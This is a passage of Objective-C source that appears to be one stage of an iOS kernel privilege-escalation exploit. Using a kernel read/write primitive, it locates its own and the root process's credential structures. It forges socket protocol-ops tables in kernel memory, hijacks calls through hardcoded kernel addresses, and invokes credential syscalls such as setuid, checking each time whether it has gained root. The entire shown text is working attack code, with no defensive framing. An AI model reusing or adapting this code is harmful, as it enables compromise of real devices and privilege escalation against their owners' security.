      NSString* rterr = nil;
      RCDemoResolveTarget(&rterr);

      uint64_t selfProc = 0, proc_ro = 0, ucSelf = 0, rootProc = 0, rootUcred = 0;
      if (RCDemoResolveProcByPID(getpid(), &selfProc) && selfProc) {
          proc_ro = P20Canon39(TXMP1Read64(selfProc + 0x18));
          ucSelf = P20Canon39(TXMP1Read64(proc_ro + 0x30));
          TXMP1_LOG(@"selfProc=%#llx proc_ro=%#llx ucSelf=%#llx csflags24=%#llx uid18=%#llx uid1c=%#llx",
                    selfProc, proc_ro, ucSelf, TXMP1Read64(proc_ro + 0x24), TXMP1Read64(ucSelf + 0x18), TXMP1Read64(ucSelf + 0x1c));
      }
      if (RCDemoResolveProcByPID(1, &rootProc) && rootProc) {
          uint64_t rpro = P20Canon39(TXMP1Read64(rootProc + 0x18));
          rootUcred = P20Canon39(TXMP1Read64(rpro + 0x30));
          TXMP1_LOG(@"rootProc=%#llx rootUcred=%#llx rootUid18=%#llx", rootProc, rootUcred, TXMP1Read64(rootUcred + 0x18));
      }

      int fdSock = socket(AF_INET, SOCK_STREAM, 0);
      gFdSock = fdSock;
      uint64_t fileTable = selfProc ? P20Canon39(TXMP1Read64(selfProc + 0xf8)) : 0;
      uint64_t sock_sop = 0, pruRt = 0;
      if (fdSock >= 0 && fileTable) {
          uint64_t fp = P20Canon39(TXMP1Read64(fileTable + (uint64_t)fdSock * 8));
          uint64_t fg = fp ? P20Canon39(TXMP1Read64(fp + 0x10)) : 0;
          gSockSo = fg ? P20Canon39(TXMP1Read64(fg + 0x38)) : 0;
          gOrigSopRaw = gSockSo ? TXMP1Read64(gSockSo + 0x20) : 0;
          sock_sop = P21RtPtr(gOrigSopRaw, kslide);
          pruRt = sock_sop ? P21RtPtr(TXMP1Read64(sock_sop + 0x48), kslide) : 0;
      }
      TXMP1_LOG(@"SO_META so=%#llx origSopRaw=%#llx sock_sop=%#llx pruRt=%#llx", gSockSo, gOrigSopRaw, sock_sop, pruRt);

      int passCount = 0;
      BOOL chainReady = NO;
      if (gSockSo && sock_sop && pruRt && fdSock >= 0 && pageAlias) {
          gOrig228 = TXMP1Read64(gSockSo + 0x228);
          gOrig230 = TXMP1Read64(gSockSo + 0x230);
          gOrig18 = TXMP1Read64(gSockSo + 0x18);
          gOrig8 = TXMP1Read64(gSockSo + 0x8);
          gFakeSop = pageAlias + 0x2000;
          gFakePru = pageAlias + 0x2200;
          BOOL wok = YES;
          uint64_t buf[32];
          if (TXMP1Read(sock_sop, buf, 24 * 8)) {
              for (int k = 0; k < 24; k++) {
                  if (krw_kwrite64(gFakeSop + (uint64_t)k * 8, buf[k]) != KRWStatusOK) { wok = NO; break; }
              }
          } else wok = NO;
          if (wok && TXMP1Read(pruRt, buf, 32 * 8)) {
              for (int k = 0; k < 32; k++) {
                  if (krw_kwrite64(gFakePru + (uint64_t)k * 8, buf[k]) != KRWStatusOK) { wok = NO; break; }
              }
          } else wok = NO;
          if (wok) wok = (krw_kwrite64(gFakeSop + 0x48, gFakePru) == KRWStatusOK);
          if (wok) wok = (krw_kwrite64(gFakeSop + 0x60, 0) == KRWStatusOK);
          if (wok) wok = (krw_kwrite64(gFakeSop + 0x68, 0) == KRWStatusOK);
          if (wok) wok = (krw_kwrite64(gFakeSop + 0x70, 0) == KRWStatusOK);
          TXMP1_LOG(@"SETUP wok=%d orig8=%#llx orig18=%#llx", wok, gOrig8, gOrig18);

          int br = -99;
          if (wok) {
              int be = RunBindOuter("B0", 0xfffffff0080c9078ULL, 0, 0, 0, 0, 0, 0, 0, 0, &br, NULL);
              TXMP1_LOG(@"B0 direct F_test br=%d errno=%#x (expect 0xc02d)", br, be);
              if (be == 0xc02d) passCount++;
          }
          if (wok && passCount >= 1) {
              int be1 = RunBindOuter("C1", 0xfffffff00acf55a8ULL, 1, 0xfffffff0080c9078ULL,
                                     0x1122334455667788ULL, 0, 0, 0, 0, 0, &br, NULL);
              TXMP1_LOG(@"C1 D_alt inner F_test br=%d errno=%#x (expect 0xc02d)", br, be1);
              if (be1 == 0xc02d) { passCount++; chainReady = YES; }
          }

          if (wok && chainReady) {
              uint64_t cs0 = TXMP1Read64(proc_ro + 0x24);
              // csops GET_STATUS (sysent[169] slot 0x7c163b0) with pid=0 (self via cur_proc) and pid=selfPid
              uint64_t pidVals[2] = {0, (uint64_t)getpid()};
              for (int i = 0; i < 2; i++) {
                  memset(gCsBuf, 0, sizeof(gCsBuf));
                  uint64_t c30 = 0;
                  int beC = RunBindOuter("csops0", 0xfffffff00acf55a8ULL, 1, 0xfffffff007c163b0ULL,
                                         selfProc, pidVals[i], 0, (uint64_t)&gCsBuf[0], 4, 0xaaaaaaaaULL, &br, &c30);
                  TXMP1_LOG(@"CSOPS_GET[%d] pid=%#llx be=%#x csflags_krw=%#llx gCsBuf0=%#llx csflags_low=%#llx (before=%#llx)",
                            i, pidVals[i], beC, TXMP1Read64(proc_ro + 0x24), gCsBuf[0], (uint64_t)((uint32_t)TXMP1Read64(proc_ro + 0x24)), cs0);
                  if (gCsBuf[0] != 0) passCount++;
              }

              // sysent[311] slot 0x7c17100 with u1=0 (skips helper) -> audit/cred block path
              uint64_t u0_311[2] = {0, 1};
              for (int i = 0; i < 2; i++) {
                  uint64_t c30 = 0;
                  int be311 = RunBindOuter("s311", 0xfffffff00acf55a8ULL, 1, 0xfffffff007c17100ULL,
                                           selfProc, u0_311[i], 0, 0, 0, 0xbbbb0000ULL + i, &br, &c30);
                  TXMP1_LOG(@"SYS311[%d] u0=%llu be=%#x c30=%#llx getuid=%d geteuid=%d", i, u0_311[i], be311, c30, getuid(), geteuid());
                  CheckRootState("after_s311");
              }

              // Credential syscall uap integer matrix (pure integers, no pointer copyin risk)
              uint64_t credSlots[6] = {
                  0xfffffff007c15600ULL, // 23 setuid
                  0xfffffff007c15fa8ULL, // 126
                  0xfffffff007c15fc0ULL, // 127
                  0xfffffff007c164d0ULL, // 181
                  0xfffffff007c164e8ULL, // 182
                  0xfffffff007c16500ULL  // 183
              };
              uint64_t combos[4][3] = {
                  {0, 0xffffffffULL, 0},
                  {0xffffffffULL, 0, 0},
                  {0, 501, 0},
                  {501, 0, 0}
              };
              for (int s = 0; s < 6; s++) {
                  for (int c = 0; c < 4; c++) {
                      uint64_t c30 = 0;
                      int beD = RunBindOuter("credM", 0xfffffff00acf55a8ULL, 1, credSlots[s],
                                             selfProc, combos[c][0], combos[c][1], combos[c][2], 0,
                                             0xcccc0000ULL | (s*16 + c), &br, &c30);
                      TXMP1_LOG(@"CREDM[%d][%d] slot=%#llx be=%#x c30=%#llx getuid=%d geteuid=%d uid18=%#llx uid1c=%#llx csf=%#llx",
                                s, c, credSlots[s], beD, c30, getuid(), geteuid(),
                                TXMP1Read64(ucSelf + 0x18), TXMP1Read64(ucSelf + 0x1c), TXMP1Read64(proc_ro + 0x24));
                      char lbl[32]; snprintf(lbl, sizeof(lbl), "credM_%d_%d", s, c);
                      CheckRootState(lbl);
                  }
              }
          }
      } else {
          TXMP1_LOG(@"SETUP skipped precheck");
      }

      if (gFdSock >= 0) close(gFdSock);
      if (krw_duo_worker_io_quarantined()) {
          ParkForever("quarantined_at_end", 0, 0);
      }
      int ds = krw_deinit();
      TXMP1_LOG(@"TXMP1 DONE krw_deinit=%d v1z25 complete passCount=%d uid=%d euid=%d",
                ds, passCount, getuid(), geteuid());
      CheckRootState("after_krw_deinit");
      if (gTraceFd >= 0) { close(gTraceFd); gTraceFd = -1; }
      finish(ds == KRWStatusOK && passCount >= 2);
    });
}
